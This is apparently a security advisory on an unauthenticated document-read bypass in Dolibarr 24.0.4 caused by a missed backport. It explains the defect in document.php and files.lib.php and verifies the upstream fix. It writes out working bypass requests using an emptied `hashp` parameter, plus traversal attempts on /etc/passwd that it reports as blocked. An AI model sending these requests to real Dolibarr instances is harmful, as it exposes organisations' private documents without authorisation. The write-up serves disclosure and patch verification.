# Dolibarr 24.0.4 — unauthenticated file read via an emptied `hashp`

| | |
|---|---|
| Fix | upstream PR [#44033](https://github.com/Dolibarr/dolibarr/pull/44033) / commit `91b0a94b`, merged 2026-12-06 |
| Backport of | PR [#43838](https://github.com/Dolibarr/dolibarr/pull/43838) (develop branch, merged 2026-12-03) |
| Affected | 24.0.x — the 24.0 branch never received #43838 |
| CVE | none found for this specific backport gap; the class matches CVE-2026-89013 but that record says "before 24.0.1" and 24.0.4 is still affected |
| Reported by | Andreas Danzebrink (edvgo.de), per the vendor's PR text |
| Tested here | 24.0.4 (vulnerable), 24.0.4 + PR #44033 (fixed) |
| Evidence grade | reproduced on 24.0.4 with a capture; fix verified by applying the upstream patch and replaying |

This is not a new bug. It is a **failed backport**: the fix landed on `develop`,
the 24.0 branch shipped without it, and the vulnerability the original fix was
written for is therefore still live in the current release. The vendor's own PR
says so in as many words:

> the 24.0 branch never received the fix of PR #43838, so it is still vulnerable
> to the original issue

---

## 1. The defect

`htdocs/document.php` decides, before loading the application, whether the page
needs a login session:

```php
if (isset($_GET["hashp"]) && !defined("NOLOGIN")) {
    $needlogin = 0;
    if (!defined("NOLOGIN")) {
        define("NOLOGIN", 1);
    }
}
```

`isset($_GET["hashp"])` tests for the parameter's **presence**, not its value.
Fifty lines later the same parameter is read through the sanitiser:

```php
$hashp = GETPOST('hashp', 'aZ09');
```

`'aZ09'` strips everything that is not alphanumeric, `_` or `-`. So a value like
`!` satisfies the `isset()` test (NOLOGIN is defined, no session is required)
and then sanitises to the empty string.

The page does not stop there. With `$hashp` empty and `$modulepart` set, it goes
down the normal document-serving path — as an **anonymous** user.

The second half of the bug is in `dol_check_secure_access_document()`
(`htdocs/core/lib/files.lib.php`):

```php
} elseif ($modulepart == 'user' && !empty($conf->user->dir_output)) {
    $canreaduser = (!empty($fuser->admin) || $fuser->hasRight('user', 'user', $lire));
    if ($fuser->id == (int) $refname) {
        $canreaduser = 1;
    }   // A user can always read its own card
```

An anonymous user has `id == 0`. A `file` parameter of `0/anything` gives
`$refname == 0`, the owner test matches, and `documents/users/0/` is readable.

## 2. What that exposes

Several moduleparts grant read unconditionally — by design, because the files
are meant to be public (company logos, editor images). `files.lib.php:4003`:

```php
if ($mode != 'read' && empty($fuser->admin)) {
    if (in_array($modulepart, array('mycompany', 'companylogo', 'graph_stock',
        'graph_fourn', 'graph_product', 'barcode', 'iconmailing', 'fckeditor',
        'editor', 'bittorrent'))) {
        $accessallowed = 0;      // write/delete only; read is not gated
    }
}
```

The intent is: *these files may be fetched without a permission check, because
they are already public.* The bug is that "no permission check" was allowed to
combine with "no login at all". The files are public **to authenticated users of
the instance**, not to the open internet.

Measured on 24.0.4:

| modulepart | maps to | anonymous read |
|---|---|---|
| `mycompany` | `documents/mycompany/` | **yes** |
| `companylogo` | `documents/mycompany/logos/` | **yes** |
| `user` | `documents/users/<id>/` | **yes, for id 0** (needs `users/0/` to exist) |
| `fckeditor` | `documents/fckeditor/` | in the unconditional list at `files.lib.php:4003`, but **not reproduced** — the request returns "File does not exist" even with the file in place, so some earlier check rejects it. Not investigated further; not claimed. |

Only the first two, and the `user`/id-0 path, are demonstrated here. The
`fckeditor` row is why the vendor's phrase "moduleparts with unconditional
access" should be read as "these are the candidates", not "all of these are
confirmed".

## 3. What was measured

Build: `yixuan/dolibarr:24.0.4`, stock 24.0.4 tree.
PoC: `poc/poc_hashp.py`. Capture: `captures/Dolibarr-24.0.4-hashp-read.pcap`.
The sentinel file `documents/mycompany/poc_sentinel.txt` contains
`POC-SENTINEL-abc123`.

| # | Request | Body | Meaning |
|---|---|---|---|
| 1 | `GET /document.php?modulepart=mycompany&file=poc_sentinel.txt` | login page | control: without `hashp` a session is required |
| 2 | `GET /document.php?hashp=%21&modulepart=mycompany&file=poc_sentinel.txt` | **`POC-SENTINEL-abc123`** | the file is served, no session |
| 3 | same, `modulepart=companylogo`, `file=logos/poc_sentinel.txt` | **served** | second unconditional modulepart |
| 4 | `…&file=../../../../etc/passwd` | `File does not exist` | **control: no traversal outside documents/** |
| 5 | `GET /` | 200 | app alive |

Every one of these returns **HTTP 200**. Request 1 returns 200 with the login
page; request 4 returns 200 with an error message. A status-code test would
score all five as successes and conclude nothing. The assertions are on body
content — row 2 is the only row that proves the bug, and row 1 is the only row
that proves row 2 is a bypass rather than a page that never required auth.

The pcap holds the bytes: frame 16 is the login page for request 1, frame 26
carries `POC-SENTINEL-abc123` for request 2.

### Scope limit — this is not arbitrary file read

`..` is normalised away before the filesystem call, so the read is confined to
the Dolibarr documents tree. Tested and recorded as a control row:

```
hashp=%21&modulepart=mycompany&file=../../../../etc/passwd   -> "File does not exist"
hashp=%21&modulepart=mycompany&file=../../../etc/passwd      -> "File does not exist"
```

The finding is "unauthenticated read of the tenant's documents", not "read any
file on the host". The distinction matters for severity: this is a
confidentiality leak of business documents, not a stepping stone to RCE by
itself.

## 4. The fix

PR #44033 changes the pre-`main.inc.php` check to apply the same rules the
sanitiser will apply later:

```php
$tmphashp = (isset($_GET["hashp"]) && is_string($_GET["hashp"]) ? trim($_GET["hashp"]) : '');
if ($tmphashp !== '' && $tmphashp != 'shared' && !preg_match('/[^a-z0-9_\-\.]/i', $tmphashp) && !defined("NOLOGIN")) {
    $needlogin = 0;
    ...
}
```

NOLOGIN is now defined only when the parameter will survive sanitisation with a
non-empty value, i.e. only when it really is a share key. And the owner test
gains the `> 0` guard:

```php
if ($fuser->id > 0 && $fuser->id == (int) $refname) {
```

Verified by applying the upstream diff to a 24.0.4 container and replaying:

| | vulnerable | with #44033 |
|---|---|---|
| no `hashp` | login page | login page |
| `hashp=%21`, `mycompany` | **served** | login page |
| `hashp=%21`, `companylogo` | **served** | not served |
| traversal to `/etc/passwd` | blocked | blocked |

PoC verdict flips in both directions, verified on four combinations
(`--expect vulnerable` and `--expect fixed`, each against each build): 2 pass,
2 fail, as required.

## 5. Why this was missed by the CVE record

NVD's CVE-2026-89013 describes the same class ("Dolibarr 23.0.4 before 24.0.1
contains an authorization bypass … read arbitrary files through the document
storage endpoints by supplying a crafted hashp parameter") and says it is fixed
in 24.0.1. It is not fixed in 24.0.4. Either the record's range is wrong, or the
earlier fix covered only a different branch/route.

What is certain and checkable: `grep -c tmphashp document.php` returns 0 on
24.0.4, and the requests above succeed. The version ranges in the advisory data
do not tell you whether your deployment is safe here — testing does.

## 6. Files

```
poc/poc_hashp.py                          reproducer; --expect vulnerable|fixed
captures/Dolibarr-24.0.4-hashp-read.pcap  50 frames, requests 1-5 above
captures/poc-hashp-run.txt                PoC stdout for that run
docker/fix_44033.diff                     the upstream patch, for the fixed run
```

The PoC needs a file to exist under `documents/mycompany/`. It does not create
it, because creating it would mean the test depends on a write primitive; the
README shows the one-line `docker exec` used to place the sentinel.
